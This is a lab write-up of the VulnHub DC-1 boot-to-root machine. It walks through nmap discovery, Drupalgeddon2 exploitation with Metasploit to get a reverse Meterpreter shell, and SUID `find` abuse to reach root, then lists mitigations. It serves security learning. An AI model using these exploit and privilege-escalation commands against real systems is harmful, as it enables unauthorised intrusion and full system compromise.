# DC-1 (VulnHub) — Penetration Testing Write-up

![Platform](https://img.shields.io/badge/Platform-VulnHub-blue)
![Difficulty](https://img.shields.io/badge/Difficulty-Beginner-green)
![Target](https://img.shields.io/badge/Target-Debian%207-red)
![Tools](https://img.shields.io/badge/Tools-Nmap%20%7C%20Metasploit-purple)

A full walkthrough of the **DC-1** boot-to-root machine from VulnHub: from network discovery to a **root shell** and the final flag.

> ⚠️ **Disclaimer:** This exercise was performed in an isolated, private VirtualBox lab for educational purposes only. DC-1 is a deliberately vulnerable training machine. Never test systems you do not own or have written permission to assess.

---

## 📋 Table of Contents
1. [Lab Setup](#1-lab-setup)
2. [Reconnaissance — Host Discovery](#2-reconnaissance--host-discovery)
3. [Scanning & Enumeration](#3-scanning--enumeration)
4. [Exploitation](#4-exploitation)
5. [Getting a Shell](#5-getting-a-shell)
6. [Privilege Escalation](#6-privilege-escalation)
7. [Final Flag](#7-final-flag)
8. [Attack Summary](#8-attack-summary)
9. [Mitigations](#9-mitigations)
10. [Lessons Learned](#10-lessons-learned)

---

## 1. Lab Setup

| Item | Details |
|------|---------|
| Hypervisor | Oracle VirtualBox |
| Network | NAT Network (`NatNetwork`) — both VMs on the same isolated subnet |
| Attacker | Kali Linux — `10.0.2.15` |
| Target | DC-1 (Debian GNU/Linux 7) — `10.0.2.3` |
| Tools | `ifconfig`, `nmap`, Metasploit Framework |

Both VMs were attached to the same VirtualBox **NAT Network** so they could reach each other while staying isolated from the home network.

![VirtualBox Manager](screenshots/01-virtualbox-manager.png)
![DC-1 network settings](screenshots/02-dc1-network.png)
![Kali network settings](screenshots/03-kali-network.png)
![DC-1 booted](screenshots/04-dc1-login.png)

---

## 2. Reconnaissance — Host Discovery

I confirmed my attacker IP with `ifconfig` (`eth0` → `10.0.2.15`), then ran a ping sweep across the subnet to find live hosts:

```bash
nmap -sn 10.0.2.15/24
```

The sweep revealed the target host at **`10.0.2.3`** (Oracle VirtualBox NIC), alongside the NAT gateway and my own Kali box.

![ifconfig](screenshots/05-ifconfig.png)
![Host discovery with nmap -sn](screenshots/06-nmap-ping-sweep.png)

---

## 3. Scanning & Enumeration

I ran an aggressive scan against the target to fingerprint open ports, services and the OS:

```bash
nmap -A 10.0.2.3
```

**Key findings:**

| Port | Service | Version |
|------|---------|---------|
| 22/tcp | SSH | OpenSSH 6.0p1 (Debian) |
| 80/tcp | HTTP | Apache httpd 2.2.22 — **Drupal 7** |
| 111/tcp | rpcbind | 2-4 |

The web server on port 80 identified itself as **Drupal 7** (`http-generator: Drupal 7`). Browsing to `http://10.0.2.3` confirmed a default Drupal site.

![nmap -A full scan](screenshots/07-nmap-full-scan.png)
![Drupal site in browser](screenshots/08-drupal-site.png)

---

## 4. Exploitation

Drupal 7 is vulnerable to **Drupalgeddon2 (CVE-2018-7600)** — a remote code execution flaw in the Forms API. I used the Metasploit module for it:

```bash
msfconsole -q
search drupal
use exploit/unix/webapp/drupal_drupalgeddon2
```

![Searching Drupal modules in Metasploit](screenshots/09-msf-search-drupal.png)

I reviewed the module options, set the target and my listener, then ran it:

```bash
options
set RHOSTS 10.0.2.3
set LHOST 10.0.2.15
run
```

![Module options](screenshots/10-msf-options.png)

The exploit succeeded — `Meterpreter session 1 opened (10.0.2.15 → 10.0.2.3)` — running as the web-server user (`www-data`).

![Exploit launched, Meterpreter session opened](screenshots/11-msf-exploit-session.png)

---

## 5. Getting a Shell

From Meterpreter I dropped to a system shell and upgraded it to a fully interactive TTY:

```bash
shell
python -c 'import pty; pty.spawn("/bin/sh")'
uname -a
# Linux DC-1 3.2.0-6-486 #1 Debian 3.2.102-1 i686 GNU/Linux
```

![Meterpreter shell](screenshots/12-shell.png)
![uname -a](screenshots/13-uname.png)

---

## 6. Privilege Escalation

I searched the filesystem for SUID binaries — files that run with the owner's privileges:

```bash
find / -perm -u=s -type f 2>/dev/null
```

The `/usr/bin/find` binary stood out: **`find` with the SUID bit set**. Because it is owned by root, its `-exec` option can be abused to spawn a root shell:

```bash
find . -exec /bin/sh \; -quit
whoami
# root
```

![SUID binaries](screenshots/14-suid-find.png)
![Root via find -exec](screenshots/15-root-shell.png)

---

## 7. Final Flag

With root access I read the final flag from root's home directory:

```bash
cd /root
ls
# thefinalflag.txt
cat thefinalflag.txt
```

> Well done!!!!
> Hopefully you've enjoyed this and learned some new skills.

![Final flag](screenshots/16-final-flag.png)

---

## 8. Attack Summary

```
Host discovery (nmap -sn)
        │
        ▼
Service scan (nmap -A)  ──►  Drupal 7 on port 80
        │
        ▼
Drupalgeddon2 (CVE-2018-7600)  ──►  www-data shell
        │
        ▼
SUID find abuse  ──►  root
        │
        ▼
thefinalflag.txt
```

---

## 9. Mitigations

- **Patch Drupal.** CVE-2018-7600 was fixed in Drupal 7.58 / 8.5.1. Keep the CMS and its modules current.
- **Remove unnecessary SUID bits.** `find` does not need to be SUID-root. Audit with `find / -perm -u=s -type f` and strip the bit where it isn't required (`chmod u-s`).
- **Run the web server with least privilege** and isolate it from sensitive binaries.
- **Keep the OS supported.** Debian 7 and Apache 2.2.22 are end-of-life; upgrade to a maintained release.

---

## 10. Lessons Learned

- Outdated CMS software is one of the fastest routes to initial access — version fingerprinting pays off immediately.
- SUID binaries are a classic and reliable privilege-escalation path; always enumerate them after getting a foothold.
- Chaining a web RCE with a local misconfiguration turns a low-privilege foothold into full system compromise.

---

*Written up as part of my hands-on security learning. Target: [DC-1 on VulnHub](https://www.vulnhub.com/entry/dc-1-1,292/).*
